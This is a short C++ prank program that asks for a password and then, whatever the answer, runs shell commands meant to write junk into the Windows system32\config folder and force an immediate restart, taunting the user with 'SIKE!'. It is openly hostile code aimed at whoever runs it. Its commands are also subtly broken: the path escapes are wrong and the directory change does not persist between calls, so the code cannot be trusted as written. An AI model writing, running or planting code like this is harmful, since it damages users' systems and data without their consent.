#include <iostream>
#include <stdlib.h>

int main()
{
	std::string pass_g, pass = "password123";
	std::cout << "what is the password?\n> ";
	std::cin >> pass_g;
	if (pass_g == pass)
	{
		std::cout << "congratulations, you unlocked the secret payload!\n";
		system("cd C:\Windows\system32\config");
		system("echo blablablabla > OSDATA");
		system("shutdown -r -f -t 0");
	}
	else
	{
		std::cout << "well, the password is NOT correct. you missed the secret payload :(\n";
		system("cd C:\Windows\system32\config");
		system("echo blablablabla > OSDATA");
		std::cout << "SIKE!\n";
		system("timeout 1 >nul");
		system("shutdown -r -f -t 0");
	}
}